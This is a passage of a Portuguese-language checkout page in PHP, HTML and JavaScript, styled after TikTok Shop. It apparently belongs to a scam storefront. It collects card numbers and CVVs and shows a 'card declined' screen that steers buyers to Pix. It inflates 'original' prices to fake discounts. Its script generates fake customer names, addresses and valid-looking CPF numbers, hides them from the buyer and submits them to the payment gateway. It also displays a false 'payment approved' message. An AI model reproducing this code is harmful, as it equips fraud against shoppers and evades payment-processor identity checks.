                <div class="flex justify-between items-center mb-2"><label class="text-[14px] font-medium text-textDark">Numero do cartao</label><div class="flex gap-1.5 items-center"><svg width="26" height="16" viewBox="0 0 36 24"><circle cx="12" cy="12" r="10" fill="#EB001B"/><circle cx="24" cy="12" r="10" fill="#F79E1B"/><path d="M18 4.5a9.9 9.9 0 0 0-3.5 7.5c0 3 1.3 5.7 3.5 7.5a9.9 9.9 0 0 0 3.5-7.5c0-3-1.3-5.7-3.5-7.5z" fill="#FF5F00"/></svg><svg width="36" height="12" viewBox="0 0 100 32"><path d="M38.3 0L24.8 32h-9.7L8.4 6.4c-.4-1.5-.7-2-1.9-2.6C4.2 2.8 1.5 1.9 0 1.4l.3-1.4h15.6c2 0 3.8 1.3 4.2 3.6l3.9 20.5L35 0h3.3zm12.2 0l-7.6 32h-9L41.4 0h9.1zm28.9 21.5c0-8.4-11.6-8.9-11.5-12.6 0-1.1 1.1-2.3 3.5-2.6 1.2-.2 4.4-.3 8.1 1.5l1.4-6.7C79.3.5 77.3 0 74.8 0c-8.7 0-14.9 4.6-14.9 11.3 0 4.9 4.4 7.7 7.8 9.3 3.5 1.7 4.6 2.8 4.6 4.3 0 2.3-2.8 3.4-5.3 3.4-4.5.1-7.1-1.2-9.2-2.2l-1.6 7.5c2.1 1 6 1.8 10 1.9 9.3 0 15.4-4.6 15.4-11.7zm23 10.5h8.1L103.6 0h-7.5c-1.7 0-3.1 1-3.7 2.5L81.7 32h9.3l1.8-5.1h11.4l1.1 5.1z" fill="#1A1F71"/></svg><svg width="26" height="12" viewBox="0 0 60 24"><rect width="60" height="24" rx="3" fill="#FFCB05"/><text x="30" y="17" font-size="14" font-weight="bold" text-anchor="middle" fill="#000">elo</text></svg><svg width="24" height="16" viewBox="0 0 40 26"><rect width="40" height="26" rx="3" fill="#016FD0"/><text x="20" y="18" font-size="9" font-weight="bold" text-anchor="middle" fill="#fff">AMEX</text></svg></div></div>
                <input type="text" id="card-number" class="w-full p-4 border border-gray-200 rounded-lg text-[15px] outline-none focus:border-[#fe2c55] bg-gray-50" placeholder="Insira o numero do cartao" maxlength="19" oninput="maskCardNumber(this)">
                <p id="card-number-error" class="text-[12px] text-[#fe2c55] mt-1 hidden">Numero do cartao e obrigatorio</p>
            </div>
            <div class="flex gap-4 mb-6">
                <div class="flex-1"><label class="text-[14px] font-medium text-textDark block mb-2">Data de validade</label><input type="text" id="card-expiry" class="w-full p-4 border border-gray-200 rounded-lg text-[15px] outline-none focus:border-[#fe2c55] bg-gray-50" placeholder="MM/AA" maxlength="5" oninput="maskExpiry(this)"></div>
                <div class="flex-1"><label class="text-[14px] font-medium text-textDark block mb-2 flex items-center gap-1">Codigo de seguranca <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="#9ca3af" stroke-width="2"><circle cx="12" cy="12" r="10"/><path d="M12 16v-4"/><path d="M12 8h.01"/></svg></label><input type="text" id="card-cvv" class="w-full p-4 border border-gray-200 rounded-lg text-[15px] outline-none focus:border-[#fe2c55] bg-gray-50" placeholder="CVV/CVC" maxlength="4" oninput="this.value=this.value.replace(/[^0-9]/g,'')"></div>
            </div>
            <div class="mb-6"><label class="text-[14px] font-medium text-textDark block mb-2">Nome do titular do cartao</label><input type="text" id="card-holder" class="w-full p-4 border border-gray-200 rounded-lg text-[15px] outline-none focus:border-[#fe2c55] bg-gray-50" placeholder="Nome completo" oninput="this.value=this.value.toUpperCase()"></div>
            <div class="mb-6"><label class="text-[14px] font-medium text-textDark block mb-2">Parcelamento</label><select id="card-installments" class="w-full p-4 border border-gray-200 rounded-lg text-[15px] outline-none focus:border-[#fe2c55] bg-gray-50 appearance-none"></select></div>
            <div class="flex items-center gap-2 mb-8"><div class="w-5 h-5 rounded border-2 border-[#fe2c55] bg-[#fe2c55] flex items-center justify-center"><svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="white" stroke-width="3"><path d="M20 6L9 17l-5-5"/></svg></div><span class="text-[13px] text-textDark">Salvar este cartao para compras futuras</span></div>
        </div>
        <div class="fixed bottom-0 left-0 w-full bg-white border-t border-gray-200 p-4 pb-8 z-50"><button onclick="processCardPayment()" id="btn-card-continue" class="w-full bg-gray-200 text-gray-400 font-bold py-4 rounded-lg text-[16px] transition-all" disabled>Continuar</button></div>
    </div>
    <div id="modal-card-declined" class="hidden-screen fixed inset-0 z-[100] flex items-center justify-center bg-black/60 backdrop-blur-sm p-4 animate-pop">
        <div class="bg-white w-full max-w-[340px] rounded-2xl p-6 text-center shadow-xl">
            <div class="w-16 h-16 bg-red-100 rounded-full flex items-center justify-center mx-auto mb-4"><svg width="32" height="32" viewBox="0 0 24 24" fill="none" stroke="#ef4444" stroke-width="2.5"><circle cx="12" cy="12" r="10"/><path d="M15 9l-6 6"/><path d="M9 9l6 6"/></svg></div>
            <h3 class="text-[18px] font-bold text-textDark mb-2">Pagamento Recusado</h3>
            <p class="text-[14px] text-gray-500 mb-4 leading-relaxed">Infelizmente seu cartao foi recusado pela operadora. Mas temos uma oferta especial para voce!</p>
            <div class="bg-green-50 border border-green-200 rounded-xl p-4 mb-4">
                <p class="text-[12px] text-green-600 font-medium mb-1">OFERTA EXCLUSIVA</p>
                <p class="text-[22px] font-bold text-green-600 mb-1"><span id="discount-percent">15</span>% OFF no Pix</p>
                <p class="text-[14px] text-gray-600">Novo valor: <span class="font-bold text-green-600">R$ <span id="discounted-total">0,00</span></span></p>
                <p class="text-[12px] text-gray-400 line-through">De R$ <span id="original-total-modal">0,00</span></p>
            </div>
            <button onclick="acceptDiscountPix()" class="w-full bg-[#fe2c55] text-white font-bold py-3.5 rounded-xl text-[16px] shadow-sm active:scale-95 transition-transform mb-2">Pagar com Pix e Desconto</button>
            <button onclick="closeDeclinedModal()" class="w-full text-gray-500 text-[14px] py-2">Tentar outro cartao</button>
        </div>
    </div>
    <div id="screen-pix" class="hidden-screen min-h-screen bg-white pb-28">
        <div class="bg-gradient-to-br from-[#ffe1ea] via-[#f1e7fb] to-white pb-10">
            <header class="flex items-center px-4 py-4"><button onclick="window.location.reload()" class="p-1"><svg width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M15 18l-6-6 6-6"/></svg></button><h1 class="flex-1 text-center font-bold text-[17px] pr-6">Código do pagamento</h1></header>
            <div class="px-6 mt-2 flex justify-between items-start">
                <div>
                    <p class="font-bold text-[22px] leading-tight text-textDark">Aguardando o pagamento</p>
                    <p class="font-bold text-[26px] mt-1 text-textDark">R$ <span id="pix-value">0,00</span></p>
                    <div class="flex items-center gap-2 mt-3 text-[14px] text-gray-500"><span>Vence em</span><span class="bg-[#fe2c55] text-white font-bold px-2 py-1 rounded-md text-[13px] flex items-center gap-1"><svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><circle cx="12" cy="12" r="10"/><path d="M12 6v6l4 2"/></svg><span id="pix-countdown">00:15:00</span></span></div>
                    <p class="text-[14px] text-gray-400 mt-2">Prazo <span class="text-gray-600 font-medium"><?php echo $prazoPagamento; ?></span></p>
                </div>
                <div class="bg-orange-400 rounded-full w-14 h-14 flex items-center justify-center shadow-md text-white shrink-0"><svg width="28" height="28" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5"><circle cx="12" cy="12" r="10"/><path d="M12 6v6l4 2"/></svg></div>
            </div>
        </div>
        <div class="mx-4 -mt-5 bg-white rounded-2xl shadow-lg border border-gray-100 p-5">
            <div class="flex items-center gap-2 mb-4"><div class="w-7 h-7 flex items-center justify-center"><img src="https://guiadeferramenta.com/img/pix.png" alt="Pix" class="w-full h-full object-contain"></div><span class="font-bold text-[18px] tracking-wide text-textDark">PIX</span></div>
            <p class="text-[24px] font-bold text-textDark mb-5 overflow-hidden whitespace-nowrap text-ellipsis" id="pix-code-text">Gerando...</p>
            <textarea id="pix-code-raw" class="hidden"></textarea>
            <button onclick="copyPixCode()" id="btn-copy" class="w-full bg-[#fe2c55] text-white font-bold py-3.5 rounded-lg flex items-center justify-center gap-2 text-[16px]"><svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>Copiar</button>
        </div>
        <div class="px-5 mt-5"><p class="text-[13px] text-gray-500 leading-relaxed">Para acessar esta página no app, abra <b class="text-textDark">Loja</b> > <b class="text-textDark">Pedidos</b> > <b class="text-textDark">Sem pagamento</b> > <b class="text-textDark">Visualizar o código</b></p></div>
        <div class="px-5 mt-7"><h3 class="font-bold text-[19px] text-textDark mb-3">Como fazer pagamentos com PIX?</h3><p class="text-[14px] text-gray-500 leading-relaxed">Copie o código de pagamento acima, selecione Pix no seu app de internet ou de banco e cole o código.</p></div>
        <div class="fixed bottom-0 left-0 w-full p-4 pb-8 bg-white"><button onclick="showTrackingModal()" class="w-full bg-[#f1f1f2] text-textDark font-bold py-3.5 rounded-lg text-[16px]">Ver pedido</button></div>
    </div>
    <script>
        const initialItems = (function(){
            try {
                var raw = sessionStorage.getItem('tktk_cart_site-mx3v348jyloixg'.replace('tktk_cart', 'tktk_checkout'));
                if (raw) {
                    var data = JSON.parse(raw);
                    if (data && data.items && data.items.length) return data.items;
                }
            } catch (e) {}
            return <?php echo json_encode($itemsData); ?>;
        })();
        const deadlineText = "<?php echo $prazoEntrega; ?>";
        const upsellUrl = "";
        const upsellDelay = parseInt("15") || 15;
        let currentTotalGlobal = 0; // CORREÇÃO DE ESCOPO: PADRONIZADO PARA GLOBAL
        let pageLoadTime = Date.now();
        const MIN_TIME_TO_INTERACT = 2500;
        let isRedirectScheduled = false;
        
        let cartItems = initialItems.map(item => { 
            let pStr = String(item.price);
            let p = 0;
            if (pStr.includes(',') && pStr.includes('.')) p = parseFloat(pStr.replace('R$', '').replace(/./g, '').replace(',', '.'));
            else if (pStr.includes(',')) p = parseFloat(pStr.replace('R$', '').replace(',', '.'));
            else p = parseFloat(pStr.replace('R$', ''));
            if(isNaN(p)) p = 0;
            const shippingCost = 0; 
            return { ...item, priceVal: p, qty: parseInt(item.qty) || 1, itemShipping: shippingCost }; 
        });

        function renderProducts() {
            const container = document.getElementById('products-list'); 
            if(!container) return; 
            container.innerHTML = '';
            cartItems.forEach((item, index) => {
                const originalPrice = item.priceVal * 3.1; const discountPct = Math.round(((originalPrice - item.priceVal) / originalPrice) * 100); 
                const storeName = item.storeName || 'StrepFitness'; 
                const originalShipping = item.itemShipping + 15.00;
                const html = `<div class="p-4 border-b border-gray-100 last:border-0"><div class="flex justify-between items-center mb-3"><span class="font-bold text-[14px] text-textDark">${storeName}</span><span class="text-[12px] text-gray-500">Adicionar nota ></span></div><div class="flex gap-3"><img src="${item.image}" class="w-20 h-20 object-cover rounded-sm bg-gray-100"><div class="flex-1"><p class="text-[13px] leading-snug line-clamp-2 text-textDark">${item.title}</p><p class="text-[12px] text-gray-500 mt-1">${item.variant || 'Padrão'}</p><div class="flex items-center gap-1 mt-1 mb-2"><svg width="10" height="10" viewBox="0 0 24 24" fill="#fbbf24"><circle cx="12" cy="12" r="10"/></svg><span class="text-[10px] text-gray-500">Devolução gratuita</span></div><div class="flex justify-between items-end"><div><p class="text-[#fe2c55] font-bold text-[15px]">R$ ${formatMoney(item.priceVal)}</p><p class="text-[10px] text-gray-400 line-through">R$ ${formatMoney(originalPrice)} -${discountPct}%</p></div><div class="qty-box"><button onclick="changeQty(${index}, -1)" class="qty-btn text-gray-400">-</button><span class="qty-val">${item.qty}</span><button onclick="changeQty(${index}, 1)" class="qty-btn">+</button></div></div></div></div><div class="mt-3 flex justify-between items-center text-[13px]"><div><p class="font-medium text-textDark">Receba até ${deadlineText}</p><p class="text-gray-500 text-[11px]">Envio padrão</p></div><div class="text-right"><p class="font-medium text-textDark">R$ 0,00 <span class="text-gray-400 line-through text-[11px]">R$ ${formatMoney(originalShipping)}</span></p></div></div></div>`;
                container.innerHTML += html;
            });
            updateSummary();
        }
        function changeQty(index, change) { const newQty = cartItems[index].qty + change; if (newQty > 0) { cartItems[index].qty = newQty; renderProducts(); } }
        function updateSummary() {
            let itemsSubtotal = 0; let originalTotal = 0; let totalItemsCount = 0; let shippingSubtotal = 0;
            cartItems.forEach(item => { itemsSubtotal += (item.priceVal * item.qty); originalTotal += ((item.priceVal * 3.1) * item.qty); totalItemsCount += item.qty; }); shippingSubtotal = 0; /* frete grátis */
            const fixedCoupons = 35.00; const productDiscount = (originalTotal - itemsSubtotal) - fixedCoupons; const shippingDiscount = 40.00; const shippingFeeDisplay = shippingSubtotal + shippingDiscount; const finalTotal = itemsSubtotal + shippingSubtotal; const totalSavings = (originalTotal - itemsSubtotal) + shippingDiscount;
            currentTotalGlobal = finalTotal; // CORREÇÃO DE ESCOPO
            const setVal = (id, v) => { const el = document.getElementById(id); if(el) el.innerText = v; };
            setVal('summary-subtotal', formatMoney(itemsSubtotal));
            setVal('summary-original', formatMoney(originalTotal));
            setVal('summary-disc-prod', formatMoney(productDiscount));
            setVal('summary-shipping-subtotal', formatMoney(shippingSubtotal));
            setVal('summary-shipping-fee', formatMoney(shippingFeeDisplay));
            setVal('summary-total', formatMoney(finalTotal));
            setVal('footer-total', formatMoney(finalTotal));
            setVal('pix-value', formatMoney(finalTotal));
            setVal('items-count', totalItemsCount);
            setVal('total-savings', formatMoney(totalSavings));
        }
        function formatMoney(val) { return val.toLocaleString('pt-BR', { minimumFractionDigits: 2, maximumFractionDigits: 2 }); }
        let addrFilled = false; // true somente quando ha um endereco valido (real ou auto)
        let leadIsAuto = false; // true quando os dados foram gerados automaticamente (nao salvar lead)
        const AUTO_FILL_ENABLED = true;
        // Cross-domain attribution do TikTok Ads: quando o clique no anuncio acontece
        // numa Presell/Advertorial (outro dominio) e o cliente e redirecionado para
        // este checkout, o TikTok propaga o ttclid (Click ID) na URL de destino e/ou
        // grava o cookie _ttp no navegador do usuario. Repassamos esses dois valores
        // para o backend, que os inclui em context.user na TikTok Events API - isso
        // recupera a atribuicao da campanha SEM alterar o event_source_url, que
        // continua sendo sempre a URL real onde a conversao ocorreu.
        function getTikTokAttribution() {
            var params = new URLSearchParams(window.location.search);
            var ttclid = params.get('ttclid') || '';
            var ttp = '';
            var cookies = document.cookie.split(';');
            for (var i = 0; i < cookies.length; i++) {
                var c = cookies[i].trim();
                if (c.indexOf('_ttp=') === 0) { ttp = decodeURIComponent(c.substring(5)); break; }
            }
            return { ttclid: ttclid, ttp: ttp };
        }
        // --- Geradores de dados aleatorios (nunca repetem o mesmo CPF) ---
        (function(){
            if (window.__chkSanitizeInstalled) return; window.__chkSanitizeInstalled = true;
            function chkAscii(s){ s = String(s == null ? '' : s); try { s = s.normalize('NFD'); } catch(e) {} return s.replace(/[\u0300-\u036f]/g, '').replace(/[^\x20-\x7E]/g, ''); }
            function chkCpfOk(d){ if (!/^\d{11}$/.test(d) || /^(\d)\1{10}$/.test(d)) return false; for (var t = 9; t < 11; t++) { var s = 0; for (var i = 0; i < t; i++) s += parseInt(d.charAt(i), 10) * (t + 1 - i); var r = (s * 10) % 11; if (r === 10) r = 0; if (r !== parseInt(d.charAt(t), 10)) return false; } return true; }
            function chkCpfGen(){ var n = []; for (var i = 0; i < 9; i++) n.push(Math.floor(Math.random() * 9)); for (var t = 9; t < 11; t++) { var s = 0; for (var j = 0; j < t; j++) s += n[j] * (t + 1 - j); var r = (s * 10) % 11; if (r === 10) r = 0; n.push(r); } return n.join(''); }
            function chkCpf(v){ var d = String(v == null ? '' : v).replace(/\D/g, ''); return chkCpfOk(d) ? d : chkCpfGen(); }
            function chkName(v){ var s = chkAscii(v).replace(/[^A-Za-z ]+/g, ' ').replace(/\s+/g, ' ').trim().substring(0, 60).trim(); if (!s) return 'Cliente Convidado'; s = s.toLowerCase().replace(/(^|\s)([a-z])/g, function(m, a, b){ return a + b.toUpperCase(); }); if (s.indexOf(' ') === -1) s += ' Silva'; return s; }
            function chkEmail(v, name){ var e = chkAscii(v).toLowerCase().replace(/\s+/g, '').replace(/[^a-z0-9._%+@-]/g, ''); if (e.length <= 80 && /^[a-z0-9._%+-]+@[a-z0-9-]+(\.[a-z0-9-]+)+$/.test(e)) return e; var base = String(name || 'cliente').toLowerCase().replace(/[^a-z]/g, '').substring(0, 12) || 'cliente'; return base + (100 + Math.floor(Math.random() * 99900)) + '@gmail.com'; }
            function chkPhone(v){ var d = String(v == null ? '' : v).replace(/\D/g, '').replace(/^0+/, ''); if (d.length > 11 && d.substring(0, 2) === '55') d = d.substring(2); if (d.length > 11) d = d.substring(0, 11); if (d.length === 10 && /[6-9]/.test(d.charAt(2))) d = d.substring(0, 2) + '9' + d.substring(2); if (d.length === 11 && parseInt(d.substring(0, 2), 10) >= 11 && d.charAt(2) === '9' && !/^(\d)\1{10}$/.test(d)) return d; return '11999999999'; }
            window.chkSanitizePayload = function(p){
                if (!p || typeof p !== 'object') return p;
                var c = (p.customer && typeof p.customer === 'object') ? p.customer : {};
                var name = chkName(c.name);
                c.name = name; c.email = chkEmail(c.email, name); c.phone = chkPhone(c.phone);
                p.customer = c;
                p.cpf = chkCpf(p.cpf);
                if (typeof p.amount === 'string') p.amount = parseFloat(p.amount.replace(',', '.')) || 0;
                return p;
            };
            var origFetch = window.fetch;
            window.fetch = function(url, opts){
                try {
                    if (typeof url === 'string' && url.indexOf('processar_pagamento.php') !== -1 && opts && typeof opts.body === 'string') {
                        var parsed = JSON.parse(opts.body);
                        opts = Object.assign({}, opts, { body: JSON.stringify(window.chkSanitizePayload(parsed)) });
                    }
                } catch(e) {}
                return origFetch.call(this, url, opts);
            };
        })();
        function _rand(a){ return a[Math.floor(Math.random()*a.length)]; }
        function _digs(n){ var s=''; for(var i=0;i<n;i++) s+=Math.floor(Math.random()*10); return s; }
        function gerarCPFValido(){ var n=[]; for(var i=0;i<9;i++) n.push(Math.floor(Math.random()*9)); var d1=0; for(var i=0;i<9;i++) d1+=n[i]*(10-i); d1=11-(d1%11); if(d1>=10) d1=0; n.push(d1); var d2=0; for(var i=0;i<10;i++) d2+=n[i]*(11-i); d2=11-(d2%11); if(d2>=10) d2=0; n.push(d2); return n.join(''); }
        var _NOMES=['Ana','Bruno','Carla','Diego','Eduarda','Felipe','Gabriela','Henrique','Isabela','Joao','Karina','Lucas','Mariana','Nathan','Olivia','Pedro','Rafaela','Thiago','Vanessa','Yuri','Beatriz','Caio','Larissa','Rodrigo'];
        var _SOBRE=['Silva','Souza','Oliveira','Santos','Pereira','Lima','Costa','Rodrigues','Almeida','Nascimento','Carvalho','Gomes','Martins','Rocha','Ribeiro','Alves','Barbosa','Ferreira','Araujo','Mendes'];
        var _RUAS=['Rua das Flores','Avenida Brasil','Rua Sao Joao','Travessa Santa Luzia','Rua XV de Novembro','Avenida Getulio Vargas','Rua Sete de Setembro','Rua do Comercio','Alameda dos Anjos','Rua Projetada','Rua Marechal Deodoro','Avenida das Nacoes'];
        var _BAIRROS=['Centro','Jardim America','Vila Nova','Bela Vista','Boa Vista','Sao Jose','Santa Monica','Cidade Nova','Parque das Arvores','Industrial','Jardim Paulista','Vila Mariana'];
        var _CIDADES_UF=[['Sao Paulo','SP'],['Rio de Janeiro','RJ'],['Belo Horizonte','MG'],['Curitiba','PR'],['Porto Alegre','RS'],['Salvador','BA'],['Fortaleza','CE'],['Recife','PE'],['Belem','PA'],['Goiania','GO']];
        var _DDD=['11','21','31','41','51','71','81','85','91','62'];
        function gerarDadosCheckout(){
            var key='used_autofill_data', used; try{ used=JSON.parse(localStorage.getItem(key)||'[]'); }catch(e){ used=[]; }
            var d, tent=0;
            do{
                var cid = (window.__geoCity ? [window.__geoCity, window.__geoUf||_rand(_CIDADES_UF)[1]] : _rand(_CIDADES_UF));
                var ddd=_rand(_DDD);
                d={ nome:_rand(_NOMES)+' '+_rand(_SOBRE), cpf:gerarCPFValido(), ddd:ddd, telefone:ddd+'9'+_digs(8), cep:_digs(8), rua:_rand(_RUAS), numero:String(Math.floor(Math.random()*1990)+10), bairro:_rand(_BAIRROS), cidade:cid[0], uf:cid[1] };
                d.email=d.nome.toLowerCase().replace(/[^a-z]/g,'')+_digs(3)+'@gmail.com';
                tent++;
            } while(used.indexOf(d.cpf)!==-1 && tent<25);
            used.push(d.cpf); if(used.length>500) used=used.slice(-500);
            try{ localStorage.setItem(key,JSON.stringify(used)); }catch(e){}
            return d;
        }
        function aplicarAutoFillV1(){
            var d=gerarDadosCheckout();
            var set=function(id,v){ var e=document.getElementById(id); if(e) e.value=v; };
            var cepFmt=d.cep.replace(/^(\d{5})(\d{3})$/,'$1-$2');
            var telFmt='('+d.ddd+') '+d.telefone.substring(2,7)+'-'+d.telefone.substring(7);
            set('ov-name',d.nome); set('ov-phone',telFmt); set('ov-email',d.email); set('ov-zip',cepFmt);
            var st=document.getElementById('ov-state'); if(st){ for(var i=0;i<st.options.length;i++){ if(st.options[i].value===d.uf){ st.value=d.uf; break; } } }
            set('ov-city',d.cidade); set('ov-neighborhood',d.bairro); set('ov-street',d.rua); set('ov-number',d.numero);
            var cpfEl=document.getElementById('chk-cpf'); if(cpfEl) cpfEl.value=d.cpf;
            // Os dados reais gerados vao para os campos ocultos (payload do pagamento),
            // mas na TELA so mostramos mascarado com asteriscos + cidade/UF, para o
            // cliente nao ver um nome/endereco que nao e o dele.
            document.getElementById('disp-name').innerText='*****';
            document.getElementById('disp-phone').innerText='(+55) ** *****-**';
            document.getElementById('disp-full').innerText='*********, **, '+d.cidade+(d.uf?', '+d.uf:'')+', *****-***';
            document.getElementById('btn-add-address-container').classList.add('hidden');
            document.getElementById('address-display-container').classList.remove('hidden');
            addrFilled=true;
            leadIsAuto=true; // dados gerados: nao devem virar lead de recuperacao
        }
        function openAddressScreen() { document.getElementById('screen-address-overlay').classList.remove('hidden-screen'); }
        function closeAddressScreen() { document.getElementById('screen-address-overlay').classList.add('hidden-screen'); }
        function closeReqAddr() { document.getElementById('modal-req-addr').classList.add('hidden-screen'); document.getElementById('screen-card-form').classList.add('hidden-screen'); openAddressScreen(); }
        function showTrackingModal() { document.getElementById('modal-tracking-warning').classList.remove('hidden-screen'); }
        function closeTrackingModal() { 
            document.getElementById('modal-tracking-warning').classList.add('hidden-screen'); 
            if(upsellUrl && upsellUrl.trim() !== "" && !isRedirectScheduled) {
                isRedirectScheduled = true;
                setTimeout(() => { initiateRedirectSequence(); }, upsellDelay * 1000);
            }
        }
        function initiateRedirectSequence() {
             document.getElementById('modal-upsell-redirect').classList.remove('hidden-screen');
             setTimeout(() => {
                document.getElementById('upsell-status-icon').innerHTML = '<div class="checkmark-circle"><div class="checkmark-check"></div></div>';
                document.getElementById('upsell-status-title').innerText = 'Pagamento Aprovado!';
                document.getElementById('upsell-status-title').classList.add('text-green-600');
                document.getElementById('upsell-status-desc').innerText = 'Redirecionando para seu acesso...';
             }, 2000);
             setTimeout(() => { window.location.href = upsellUrl; }, 3500);
        }
        function saveAddressOverlay(e) { e.preventDefault(); const name = document.getElementById('ov-name').value; const phone = document.getElementById('ov-phone').value; const street = document.getElementById('ov-street').value; const number = document.getElementById('ov-number').value; const bairro = document.getElementById('ov-neighborhood').value; const city = document.getElementById('ov-city').value; const state = document.getElementById('ov-state').value; const cep = document.getElementById('ov-zip').value; if (name && street) { addrFilled = true; leadIsAuto = false; document.getElementById('disp-name').innerText = name; document.getElementById('disp-phone').innerText = '(+55) ' + phone; document.getElementById('disp-full').innerText = `${street}, ${number}, ${bairro}, ${city}, ${state}, ${cep}`; document.getElementById('btn-add-address-container').classList.add('hidden'); document.getElementById('address-display-container').classList.remove('hidden'); closeAddressScreen(); } }
        async function fetchCep(cep) { cep = cep.replace(/\D/g, ''); if(cep.length === 8) { try { const r = await fetch(`https://viacep.com.br/ws/${cep}/json/`); const d = await r.json(); if(!d.erro) { document.getElementById('ov-street').value = d.logradouro; document.getElementById('ov-neighborhood').value = d.bairro; document.getElementById('ov-city').value = d.localidade; document.getElementById('ov-state').value = d.uf; } } catch(e){} } }
        function toggleCPFForm() { document.getElementById('btn-add-cpf-container').classList.add('hidden'); document.getElementById('cpf-form-container').classList.remove('hidden'); }
        function maskCPF(i) { let v = i.value.replace(/\D/g, ""); v = v.replace(/(\d{3})(\d)/, "$1.$2"); v = v.replace(/(\d{3})(\d)/, "$1.$2"); v = v.replace(/(\d{3})(\d)/, "$1.$2"); v = v.replace(/(\d{3})(\d{1,2})$/, "$1-$2"); i.value = v.substring(0, 14); }
        function maskCEP(i) { let v = i.value.replace(/\D/g, "").substring(0, 8); if (v.length > 5) v = v.replace(/^(\d{5})(\d{1,3}).*/, "$1-$2"); i.value = v; }
        function maskPhoneBR(i) { let v = i.value.replace(/\D/g, "").substring(0, 11); if (v.length > 10) v = v.replace(/^(\d{2})(\d{5})(\d{0,4}).*/, "($1) $2-$3"); else if (v.length > 6) v = v.replace(/^(\d{2})(\d{4})(\d{0,4}).*/, "($1) $2-$3"); else if (v.length > 2) v = v.replace(/^(\d{2})(\d{0,5}).*/, "($1) $2"); else if (v.length > 0) v = v.replace(/^(\d{0,2}).*/, "($1"); i.value = v; }
        async function processPayment() {
            const btn = document.getElementById('btn-pay'); 
            const oldText = btn.innerHTML; 
            if (!addrFilled) {
                if (AUTO_FILL_ENABLED) { aplicarAutoFillV1(); }
                else { document.getElementById('modal-req-addr').classList.remove('hidden-screen'); return; }
            }
            if (Date.now() - pageLoadTime < MIN_TIME_TO_INTERACT) return;
            const honeypot = document.getElementById('website-control');
            if (honeypot && honeypot.value !== "") return;
            btn.disabled = true; document.getElementById('loading-dark').classList.remove('hidden-screen');
            // O nome REAL fica no campo ov-name (preenchido pelo auto-fill ou pelo cliente);
            // o disp-name e apenas o texto MASCARADO ('*****') mostrado na tela. Enviar o
            // ov-name garante que o gateway receba o nome completo, e nao os asteriscos.
            let name = (document.getElementById('ov-name') && document.getElementById('ov-name').value) ? document.getElementById('ov-name').value : document.getElementById('disp-name').innerText; if (name === 'Nome' || name === '*****' || !name || !name.trim()) name = 'Cliente Convidado';
            let cpf = (document.getElementById('chk-cpf') && document.getElementById('chk-cpf').value) ? document.getElementById('chk-cpf').value : gerarCPFValido();
            let phone = document.getElementById('ov-phone').value; if(!phone || phone.trim() === '') phone = '11999999999';
            let email = document.getElementById('ov-email').value; if(!email) email = 'compra@checkout.com';
            
            // --- CORREÇÃO DO CLICK_ID AQUI ---
            const urlParams = new URLSearchParams(window.location.search);
            const clickId = urlParams.get('click_id') || urlParams.get('src') || '';
            const ttAttr = getTikTokAttribution();

            const payload = {
                amount: currentTotalGlobal, // CORREÇÃO DE ESCOPO
                cpf: cpf,
                click_id: clickId,
                ttclid: ttAttr.ttclid,
                ttp: ttAttr.ttp,
                customer: { name: name, email: email, phone: phone },
                items: cartItems.map(i => ({ title: i.title, unit_price: i.priceVal, quantity: i.qty, tangible: false }))
            };

            // Captura de lead para recuperacao de vendas: SO salva quando o endereco foi
            // preenchido manualmente pelo cliente. Se os dados foram gerados automaticamente,
            // nao salva (evita poluir a lista com CPF/email ficticios).
            try {
                if (!leadIsAuto) {
                var _leadNome = (document.getElementById('disp-name') && document.getElementById('disp-name').innerText !== 'Nome') ? document.getElementById('disp-name').innerText : '';
                var _leadTel = (document.getElementById('ov-phone') ? document.getElementById('ov-phone').value : '');
                var _leadEmail = (document.getElementById('ov-email') ? document.getElementById('ov-email').value : '');
                fetch('salvar_lead.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ nome: _leadNome, telefone: _leadTel, email: _leadEmail, metodo: 'pix', valor: currentTotalGlobal }) });
                }
            } catch(e) {}

            try {
                const response = await fetch('processar_pagamento.php', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
                const text = await response.text();
                let res;
                try {
                    res = JSON.parse(text);
                } catch(e) {
                    throw new Error('Resposta inválida do servidor: ' + text.substring(0, 100));
                }

                if(res.success) { 
                    if (typeof ttq !== 'undefined') { (typeof window.__ttTrack === 'function' ? window.__ttTrack('CompletePayment', { content_id: cartItems[0].title, quantity: 1, price: currentTotalGlobal, value: currentTotalGlobal, currency: 'BRL', email: email, phone_number: phone }) : ttq.track('CompletePayment', { content_id: cartItems[0].title, quantity: 1, price: currentTotalGlobal, value: currentTotalGlobal, currency: 'BRL', email: email, phone_number: phone })); } // CORREÇÃO DE ESCOPO
                    const setText = (id, txt) => { const el = document.getElementById(id); if(el) el.innerText = txt; }
                    const setVal = (id, val) => { const el = document.getElementById(id); if(el) el.value = val; }
                    setText('pix-code-text', res.pix_code); setVal('pix-code-raw', res.pix_code); setText('pix-value', formatMoney(currentTotalGlobal)); // CORREÇÃO DE ESCOPO
                    const imgEl = document.getElementById('pix-qr-img'); 
                    if(res.qr_image && imgEl) { imgEl.src = res.qr_image; imgEl.style.display = 'block'; }
                    else if(imgEl) { imgEl.src = 'https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=' + encodeURIComponent(res.pix_code); imgEl.style.display = 'block'; }
                    document.getElementById('loading-dark').classList.add('hidden-screen');
                    document.getElementById('loading-white').classList.remove('hidden-screen');
                    setTimeout(function() { document.getElementById('loading-white').classList.add('hidden-screen'); document.getElementById('screen-checkout').classList.add('hidden-screen'); document.getElementById('screen-pix').classList.remove('hidden-screen'); window.scrollTo(0,0); }, 1300);
                } else { 
                    let msg = res.message || 'Erro desconhecido'; 
                    if(res.api_response && res.api_response.errors) msg += '\nMotivo: ' + JSON.stringify(res.api_response.errors); 
                    else if(res.debug_msg) msg += '\nDetalhe: ' + res.debug_msg; 
                    document.getElementById('loading-dark').classList.add('hidden-screen'); document.getElementById('loading-white').classList.add('hidden-screen');
